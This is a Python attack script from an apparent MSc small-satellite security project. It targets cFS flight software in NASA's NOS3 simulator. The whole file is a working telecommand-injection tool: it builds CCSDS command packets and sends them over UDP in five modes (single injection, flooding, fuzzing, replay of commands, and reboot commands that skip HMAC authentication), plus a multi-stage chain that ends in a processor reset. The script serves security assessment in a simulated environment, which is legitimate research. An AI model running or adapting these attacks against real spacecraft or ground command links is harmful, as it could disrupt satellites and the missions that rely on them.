#!/usr/bin/env python3
"""
Telecommand Injection Attack Simulation for NOS3
=================================================

Simulates unauthorised command injection against a small-satellite flight
software stack running inside NASA's NOS3 environment.  Commands are
constructed using the CCSDS Space Packet Protocol format expected by the
cFS (core Flight System) command-ingest application.

Attack modes
------------
1. single    – inject one crafted command (e.g. no-op, reboot, mode-change)
2. flood     – rapid-fire command stream to overwhelm the command pipeline
3. fuzz      – send malformed / boundary-value packets to probe parser robustness
4. replay    – capture a legitimate command and re-send it after a delay
5. auth_bypass – send valid-looking commands without the expected HMAC field

All modes support --dry-run, which builds and logs packets without
transmitting them, so the script can be demonstrated safely without a
running NOS3 instance.

Usage
-----
    python3 telecommand-injection.py --mode single --target-cmd noop --dry-run
    python3 telecommand-injection.py --mode flood --count 500 --delay 0.01
    python3 telecommand-injection.py --mode fuzz --iterations 100
    python3 telecommand-injection.py --config ../configs/nos3-config.yaml

Author : Shrivatsa Deshpande
Project: MSc Cyber Security – Cybersecurity Assessment of Small Satellites
"""

from __future__ import annotations

import argparse
import hashlib
import hmac
import json
import logging
import os
import random
import socket
import struct
import sys
import time
try:
    import yaml
except ImportError:
    yaml = None  # Optional: only needed when --config is used
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
from pathlib import Path
from typing import Optional

# ---------------------------------------------------------------------------
# Constants – CCSDS & cFS defaults
# ---------------------------------------------------------------------------

# CCSDS primary-header bit-field positions
CCSDS_VERSION = 0          # 3 bits – always 000
CCSDS_TYPE_CMD = 1         # 1 bit  – 1 = command
CCSDS_SEC_HDR_FLAG = 1     # 1 bit  – secondary header present
CCSDS_SEQ_STANDALONE = 3   # 2 bits – 11 = standalone packet

# Default cFS application IDs (configurable via YAML)
DEFAULT_CMD_APIDS = {
    "noop":        0x1880,   # CI_LAB / Command Ingest no-op
    "reset_ctrs":  0x1881,   # CI_LAB reset counters
    "reboot":      0x1806,   # Executive Services processor reset
    "mode_change": 0x1882,   # Hypothetical mode-change command
    "tlm_enable":  0x1890,   # Telemetry Output enable
    "tlm_disable": 0x1891,   # Telemetry Output disable
}

# Default command function codes
DEFAULT_CMD_FNCODES = {
    "noop":        0,
    "reset_ctrs":  1,
    "reboot":      2,
    "mode_change": 3,
    "tlm_enable":  4,
    "tlm_disable": 5,
}

# Default NOS3 network settings
DEFAULT_CMD_HOST = "127.0.0.1"
DEFAULT_CMD_PORT = 5010       # COSMOS cmd interface
DEFAULT_TLM_PORT = 5011       # COSMOS tlm interface

# Logging format
LOG_FMT = "%(asctime)s | %(levelname)-8s | %(message)s"
LOG_DATE = "%Y-%m-%dT%H:%M:%S"


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

class AttackMode(str, Enum):
    SINGLE = "single"
    FLOOD = "flood"
    FUZZ = "fuzz"
    REPLAY = "replay"
    AUTH_BYPASS = "auth_bypass"


@dataclass
class CCSDSCommandPacket:
    """Represents a CCSDS Space Packet with a cFS-style secondary header."""

    apid: int                       # Application Process Identifier (11 bits)
    function_code: int = 0          # cFS command function code
    sequence_count: int = 0         # Packet sequence count (14 bits)
    payload: bytes = b""            # Optional payload after the secondary header
    checksum: Optional[int] = None  # cFS checksum byte

    # ---- construction helpers ----

    def primary_header(self) -> bytes:
        """Build the 6-byte CCSDS primary header."""
        # Word 0: version (3) | type (1) | sec-hdr flag (1) | APID (11)
        word0 = (
            (CCSDS_VERSION << 13)
            | (CCSDS_TYPE_CMD << 12)
            | (CCSDS_SEC_HDR_FLAG << 11)
            | (self.apid & 0x07FF)
        )
        # Word 1: sequence flags (2) | sequence count (14)
        word1 = (CCSDS_SEQ_STANDALONE << 14) | (self.sequence_count & 0x3FFF)
        # Word 2: data length = (total bytes after primary header) - 1
        data_length = self._secondary_header_len() + len(self.payload) - 1
        return struct.pack(">HHH", word0, word1, data_length)

    def secondary_header(self) -> bytes:
        """Build the 2-byte cFS command secondary header (fc + checksum)."""
        cs = self.checksum if self.checksum is not None else self._compute_checksum()
        return struct.pack(">BB", self.function_code & 0x7F, cs & 0xFF)

    def to_bytes(self) -> bytes:
        """Serialise the complete packet."""
        return self.primary_header() + self.secondary_header() + self.payload

    def hex_dump(self) -> str:
        """Human-readable hex dump of the packet."""
        raw = self.to_bytes()
        return " ".join(f"{b:02X}" for b in raw)

    # ---- internals ----

    @staticmethod
    def _secondary_header_len() -> int:
        return 2  # function_code + checksum

    def _compute_checksum(self) -> int:
        """XOR-based checksum over the full packet (cFS convention)."""
        blob = self.primary_header() + struct.pack(">B", self.function_code) + self.payload
        cs = 0xFF
        for b in blob:
            cs ^= b
        return cs


@dataclass
class AttackResult:
    """Structured record of a single attack action."""

    timestamp: str
    mode: str
    target_command: str
    apid: int
    function_code: int
    packet_hex: str
    packet_size: int
    transmitted: bool
    response_received: bool = False
    response_bytes: int = 0
    response_time_ms: float = 0.0
    notes: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# Attack Logger
# ---------------------------------------------------------------------------

class AttackLogger:
    """Writes structured JSON-lines log files for post-run evaluation."""

    def __init__(self, log_dir: Path, run_id: str):
        self.log_dir = log_dir
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.run_id = run_id
        self.log_path = self.log_dir / f"tc_inject_{run_id}.jsonl"
        self.results: list[AttackResult] = []
        self._fh = open(self.log_path, "w", encoding="utf-8")

    def record(self, result: AttackResult) -> None:
        self.results.append(result)
        self._fh.write(json.dumps(result.to_dict()) + "\n")
        self._fh.flush()

    def summary(self) -> dict:
        total = len(self.results)
        transmitted = sum(1 for r in self.results if r.transmitted)
        responses = sum(1 for r in self.results if r.response_received)
        avg_resp = 0.0
        if responses:
            avg_resp = sum(r.response_time_ms for r in self.results if r.response_received) / responses
        return {
            "run_id": self.run_id,
            "total_packets": total,
            "transmitted": transmitted,
            "responses_received": responses,
            "success_rate_pct": round(100 * responses / max(transmitted, 1), 2),
            "avg_response_ms": round(avg_resp, 3),
        }

    def close(self) -> None:
        summary = self.summary()
        self._fh.write(json.dumps({"_summary": summary}) + "\n")
        self._fh.close()
        logging.info("Attack log written to %s", self.log_path)
        logging.info("Summary: %s", json.dumps(summary, indent=2))


# ---------------------------------------------------------------------------
# Telecommand Injector
# ---------------------------------------------------------------------------

class TelecommandInjector:
    """Main attack class – builds packets and optionally sends them to NOS3."""

    def __init__(
        self,
        host: str = DEFAULT_CMD_HOST,
        port: int = DEFAULT_CMD_PORT,
        apids: Optional[dict] = None,
        fncodes: Optional[dict] = None,
        dry_run: bool = True,
        log_dir: Path = Path("../logs"),
        hmac_key: Optional[bytes] = None,
    ):
        self.host = host
        self.port = port
        self.apids = apids or dict(DEFAULT_CMD_APIDS)
        self.fncodes = fncodes or dict(DEFAULT_CMD_FNCODES)
        self.dry_run = dry_run
        self.hmac_key = hmac_key
        self.seq_counter = 0

        run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        self.logger = AttackLogger(log_dir, run_id)

        self._sock: Optional[socket.socket] = None
        if not self.dry_run:
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock.settimeout(2.0)

    # ---- packet construction ----

    def _next_seq(self) -> int:
        seq = self.seq_counter
        self.seq_counter = (self.seq_counter + 1) & 0x3FFF
        return seq

    def build_packet(
        self,
        cmd_name: str,
        payload: bytes = b"",
        corrupt_checksum: bool = False,
        skip_hmac: bool = False,
    ) -> CCSDSCommandPacket:
        apid = self.apids.get(cmd_name, 0x1880)
        fc = self.fncodes.get(cmd_name, 0)

        # If HMAC-based authentication is expected, append (or skip) it
        if self.hmac_key and not skip_hmac:
            tag = hmac.new(self.hmac_key, payload, hashlib.sha256).digest()[:8]
            payload = payload + tag

        pkt = CCSDSCommandPacket(
            apid=apid,
            function_code=fc,
            sequence_count=self._next_seq(),
            payload=payload,
        )

        if corrupt_checksum:
            pkt.checksum = random.randint(0, 255)

        return pkt

    # ---- transmission ----

    def _send(self, pkt: CCSDSCommandPacket) -> AttackResult:
        raw = pkt.to_bytes()
        result = AttackResult(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            mode="transmit",
            target_command="",
            apid=pkt.apid,
            function_code=pkt.function_code,
            packet_hex=pkt.hex_dump(),
            packet_size=len(raw),
            transmitted=False,
        )

        if self.dry_run:
            result.notes = "dry-run; packet not transmitted"
            logging.info("[DRY-RUN] Packet built: %s (%d bytes)", pkt.hex_dump(), len(raw))
        else:
            try:
                t0 = time.monotonic()
                self._sock.sendto(raw, (self.host, self.port))
                result.transmitted = True
                logging.info("[SENT] %d bytes -> %s:%d", len(raw), self.host, self.port)

                # Attempt to read response (non-blocking, best-effort)
                try:
                    resp, _ = self._sock.recvfrom(4096)
                    dt = (time.monotonic() - t0) * 1000
                    result.response_received = True
                    result.response_bytes = len(resp)
                    result.response_time_ms = round(dt, 3)
                except socket.timeout:
                    result.notes = "no response within timeout"
            except OSError as exc:
                result.notes = f"send error: {exc}"
                logging.warning("Send failed: %s", exc)

        return result

    # ---- attack scenarios ----

    def single_inject(self, cmd_name: str = "noop") -> None:
        """Inject a single command."""
        logging.info("=== Single Command Injection: %s ===", cmd_name)
        pkt = self.build_packet(cmd_name)
        result = self._send(pkt)
        result.mode = AttackMode.SINGLE.value
        result.target_command = cmd_name
        self.logger.record(result)

    def flood_attack(self, cmd_name: str = "noop", count: int = 100, delay: float = 0.01) -> None:
        """Rapid-fire command flood."""
        logging.info("=== Flood Attack: %s × %d (delay=%.4fs) ===", cmd_name, count, delay)
        for i in range(count):
            pkt = self.build_packet(cmd_name)
            result = self._send(pkt)
            result.mode = AttackMode.FLOOD.value
            result.target_command = cmd_name
            result.notes = f"flood packet {i+1}/{count}"
            self.logger.record(result)
            time.sleep(delay)

    def fuzz_attack(self, iterations: int = 50) -> None:
        """Send malformed packets with randomised fields."""
        logging.info("=== Fuzz Attack: %d iterations ===", iterations)
        for i in range(iterations):
            # Randomise APID, function code, payload, and optionally corrupt checksum
            apid = random.randint(0, 0x07FF)
            fc = random.randint(0, 127)
            payload_len = random.randint(0, 64)
            payload = os.urandom(payload_len)
            corrupt = random.random() < 0.5

            pkt = CCSDSCommandPacket(
                apid=apid,
                function_code=fc,
                sequence_count=self._next_seq(),
                payload=payload,
                checksum=random.randint(0, 255) if corrupt else None,
            )

            result = self._send(pkt)
            result.mode = AttackMode.FUZZ.value
            result.target_command = f"fuzz_apid_{apid:#06x}_fc_{fc}"
            result.notes = f"fuzz iteration {i+1}/{iterations}; corrupted_cs={corrupt}"
            self.logger.record(result)
            time.sleep(0.005)

    def replay_attack(self, cmd_name: str = "noop", replay_count: int = 5, replay_delay: float = 2.0) -> None:
        """Build one legitimate command, then replay it multiple times."""
        logging.info("=== Replay Attack: %s × %d (delay=%.1fs) ===", cmd_name, replay_count, replay_delay)
        pkt = self.build_packet(cmd_name)
        for i in range(replay_count):
            result = self._send(pkt)
            result.mode = AttackMode.REPLAY.value
            result.target_command = cmd_name
            result.notes = f"replay {i+1}/{replay_count}; same seq_count={pkt.sequence_count}"
            self.logger.record(result)
            time.sleep(replay_delay)

    def auth_bypass_attack(self, cmd_name: str = "reboot") -> None:
        """Send a high-impact command without the HMAC authentication tag."""
        logging.info("=== Auth Bypass Attack: %s (no HMAC) ===", cmd_name)
        pkt = self.build_packet(cmd_name, skip_hmac=True)
        result = self._send(pkt)
        result.mode = AttackMode.AUTH_BYPASS.value
        result.target_command = cmd_name
        result.notes = "HMAC tag intentionally omitted"
        self.logger.record(result)

    def multi_command_inject(self) -> None:
        """Inject a sequence of escalating commands (recon → mode change → reboot)."""
        logging.info("=== Multi-Stage Command Injection ===")
        chain = ["noop", "reset_ctrs", "mode_change", "reboot"]
        for cmd in chain:
            logging.info("  Stage: %s", cmd)
            pkt = self.build_packet(cmd)
            result = self._send(pkt)
            result.mode = AttackMode.SINGLE.value
            result.target_command = cmd
            result.notes = f"multi-stage chain step: {cmd}"
            self.logger.record(result)
            time.sleep(0.5)

    # ---- lifecycle ----

    def close(self) -> None:
        self.logger.close()
        if self._sock:
            self._sock.close()


# ---------------------------------------------------------------------------
# Configuration loader
# ---------------------------------------------------------------------------

def load_config(config_path: str) -> dict:
    """Load attack configuration from YAML file."""
    if yaml is None:
        logging.warning("PyYAML not installed — cannot load config file. Using defaults.")
        return {}
    path = Path(config_path)
    if not path.exists():
        logging.warning("Config file not found: %s — using defaults", config_path)
        return {}
    with open(path, "r", encoding="utf-8") as f:
        cfg = yaml.safe_load(f) or {}
    logging.info("Loaded configuration from %s", config_path)
    return cfg


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Telecommand Injection Attack — NOS3 Simulation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--mode", type=str, default="single",
                    choices=[m.value for m in AttackMode],
                    help="Attack mode (default: single)")
    p.add_argument("--target-cmd", type=str, default="noop",
                    help="Target command name (default: noop)")
    p.add_argument("--host", type=str, default=DEFAULT_CMD_HOST,
                    help="NOS3 command-ingest host")
    p.add_argument("--port", type=int, default=DEFAULT_CMD_PORT,
                    help="NOS3 command-ingest UDP port")
    p.add_argument("--count", type=int, default=100,
                    help="Number of packets for flood/fuzz modes")
    p.add_argument("--delay", type=float, default=0.01,
                    help="Inter-packet delay in seconds (flood mode)")
    p.add_argument("--replay-delay", type=float, default=2.0,
                    help="Delay between replayed packets")
    p.add_argument("--config", type=str, default=None,
                    help="Path to YAML config file")
    p.add_argument("--dry-run", action="store_true",
                    help="Build packets but do not transmit")
    p.add_argument("--log-dir", type=str, default=None,
                    help="Directory for attack logs")
    p.add_argument("--multi-stage", action="store_true",
                    help="Run multi-stage escalation chain")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Enable debug-level logging")
    return p.parse_args()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format=LOG_FMT,
        datefmt=LOG_DATE,
    )

    # Load optional YAML config
    cfg = {}
    if args.config:
        cfg = load_config(args.config)

    tc_cfg = cfg.get("telecommand_injection", {})
    net_cfg = cfg.get("nos3_network", {})

    host = net_cfg.get("cmd_host", args.host)
    port = net_cfg.get("cmd_port", args.port)
    log_dir = Path(args.log_dir or tc_cfg.get("log_dir", "../logs"))

    apids = tc_cfg.get("apids", None)
    fncodes = tc_cfg.get("function_codes", None)
    hmac_key_hex = tc_cfg.get("hmac_key", None)
    hmac_key = bytes.fromhex(hmac_key_hex) if hmac_key_hex else None

    injector = TelecommandInjector(
        host=host,
        port=port,
        apids=apids,
        fncodes=fncodes,
        dry_run=args.dry_run,
        log_dir=log_dir,
        hmac_key=hmac_key,
    )

    logging.info("=" * 60)
    logging.info("TELECOMMAND INJECTION ATTACK SIMULATION")
    logging.info("Target : %s:%d", host, port)
    logging.info("Mode   : %s", args.mode)
    logging.info("Dry-run: %s", args.dry_run)
    logging.info("=" * 60)

    try:
        if args.multi_stage:
            injector.multi_command_inject()
        elif args.mode == AttackMode.SINGLE.value:
            injector.single_inject(args.target_cmd)
        elif args.mode == AttackMode.FLOOD.value:
            injector.flood_attack(args.target_cmd, args.count, args.delay)
        elif args.mode == AttackMode.FUZZ.value:
            injector.fuzz_attack(args.count)
        elif args.mode == AttackMode.REPLAY.value:
            injector.replay_attack(args.target_cmd, args.count, args.replay_delay)
        elif args.mode == AttackMode.AUTH_BYPASS.value:
            injector.auth_bypass_attack(args.target_cmd)
    except KeyboardInterrupt:
        logging.info("Attack interrupted by user")
    finally:
        injector.close()


if __name__ == "__main__":
    main()